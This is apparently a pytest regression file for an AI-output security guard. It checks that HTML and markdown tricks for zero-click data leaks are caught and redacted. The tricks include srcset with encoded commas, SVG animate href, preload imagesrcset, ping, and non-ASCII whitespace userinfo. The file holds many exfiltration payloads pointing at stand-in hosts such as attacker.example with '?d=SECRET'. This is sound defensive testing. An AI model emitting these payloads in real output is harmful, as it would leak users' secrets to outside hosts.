"""Regressions for the round-3 middleware detection review: HTML attributes read the way a
browser tokenises them, srcset decoded before it is split, zero-click fetches through
imagesrcset and SVG animation, and a redaction that builds a new image."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    Action,
    BlocklistLinkValidator,
    ExfilLinkValidator,
    MaxLengthValidator,
    OutputGuard,
)
from agentsec.middleware.validators.base import redact_hmac, redact_key
from agentsec.sandbox.blocklist import Blocklist

_KEY = b"t" * 32  # test fingerprint_key: violation details name the host only as host_hmac


def _flags(v, host: str) -> bool:
    """The violation is for ``host``, named by its keyed fingerprint and not in the message."""
    mac = redact_hmac(redact_key(_KEY), host)
    return (v.detail or {}).get("host_hmac") == mac and host not in v.message


_LEAKS = [
    # A quote inside an unquoted value is an ordinary character, not the start of a value.
    '<div>\n<img alt=a"b src=//attacker.example/?d=SECRET>\n</div>',
    "<div>\n<img alt=a'b src=//attacker.example/?d=SECRET>\n</div>",
    '<img alt=a"b src=//attacker.example/x>',
    # A fake tag's quote inside a comment must not swallow the real tag after "-->".
    '<!-- <x a=" --> <img src=//attacker.example/?d=SECRET> " -->',
    # Character references are decoded before srcset is split into candidates.
    '<img srcset="//ok.example/a.png 9x&#44;//attacker.example/?d=SECRET 1x">',
    '<img srcset="//ok.example/a.png 9x&comma;//attacker.example/?d=SECRET 1x">',
    # Preload images and SVG animation fetch with no click.
    '<link rel=preload as=image imagesrcset="//attacker.example/?d=SECRET 1x">',
    "<svg><image width=10 height=10><set attributeName=href to=//attacker.example/?d=SECRET />"
    "</image></svg>",
    '<svg><image><animate attributeName=href values="x.png;//attacker.example/?d=SECRET" />'
    "</image></svg>",
    '<svg><image><animate attributeName=href from="//attacker.example/?d=SECRET" by=x />'
    "</image></svg>",
]


@pytest.mark.parametrize("text", _LEAKS)
def test_zero_click_html_fetch_never_reaches_output(text: str) -> None:
    result = OutputGuard.default().process(text)
    assert result.violations
    assert "attacker.example" not in result.text


@pytest.mark.parametrize("text", _LEAKS)
def test_zero_click_html_fetch_reads_as_image(text: str) -> None:
    # Allowing ok.example must not hide the attacker candidate behind it.
    found = ExfilLinkValidator(["ok.example"], links_action=None, fingerprint_key=_KEY).check(text)
    assert any("image" in v.message and _flags(v, "attacker.example") for v in found), found


def test_ping_is_decoded_before_it_is_split() -> None:
    found = ExfilLinkValidator(["ok.example"], fingerprint_key=_KEY).check(
        '<a ping="//ok.example/x&#32;//evil.test/y">'
    )
    assert any(_flags(v, "evil.test") for v in found), found


def test_quoted_values_still_read() -> None:
    assert not ExfilLinkValidator().check("<img alt=\"a > b\" title='c'>")
    found = ExfilLinkValidator().check('<img alt="x" src="//attacker.example/y">')
    assert [v.message for v in found] == ["external image URL"]


def test_redaction_that_builds_a_new_image_is_withheld() -> None:
    blocklist = Blocklist.from_entries(domains=["bad.github.io"])
    guard = OutputGuard([ExfilLinkValidator(["*.github.io"]), BlocklistLinkValidator(blocklist)])
    result = guard.process(
        "see [docs](//bad.github.io) and !//bad.github.io(//attacker.example/?d=SECRET)"
    )
    assert not result.allowed
    assert "attacker.example" not in result.text


def test_plain_blocklist_redaction_still_passes() -> None:
    blocklist = Blocklist.from_entries(domains=["bad.github.io"])
    guard = OutputGuard([ExfilLinkValidator(["*.github.io"]), BlocklistLinkValidator(blocklist)])
    result = guard.process("see [docs](//bad.github.io) and [ok](//good.github.io)")
    assert result.allowed
    assert result.text == "see [docs]([removed-external-url]) and [ok](//good.github.io)"


# A browser splits srcset and ping on ASCII whitespace only, so to it "ok.example\xa0" is
# userinfo and the host is attacker.example.
@pytest.mark.parametrize("ws", ["\xa0", "\x85", "\u3000", "\u2003"])
@pytest.mark.parametrize(
    "markup",
    [
        '<img srcset="//ok.example{ws}@attacker.example/?d=S 1x">',
        '<link rel=preload as=image imagesrcset="//ok.example{ws}@attacker.example/?d=S 1x">',
        '<a ping="//ok.example{ws}@attacker.example/?d=S">x</a>',
    ],
)
def test_list_attributes_split_on_ascii_whitespace_only(markup: str, ws: str) -> None:
    result = OutputGuard.default(allowed_hosts=["ok.example"]).process(markup.format(ws=ws))
    assert result.violations
    assert "attacker.example" not in result.text


def test_srcset_ascii_whitespace_still_splits_descriptor() -> None:
    assert not ExfilLinkValidator(["ok.example"]).check('<img srcset="//ok.example/a\t2x">')


def test_truncation_before_a_longer_placeholder_is_cut_again() -> None:
    guard = OutputGuard([MaxLengthValidator(60, Action.REDACT), ExfilLinkValidator()])
    result = guard.process("see ![x](//a.io/y) and some more text here ok fine okay")
    assert result.allowed
    assert len(result.text) == 60
    assert "a.io" not in result.text


def test_blocking_max_length_after_a_longer_placeholder_still_blocks() -> None:
    guard = OutputGuard([ExfilLinkValidator(), MaxLengthValidator(40)])
    assert not guard.process("see ![x](//a.io/y) and more text").allowed
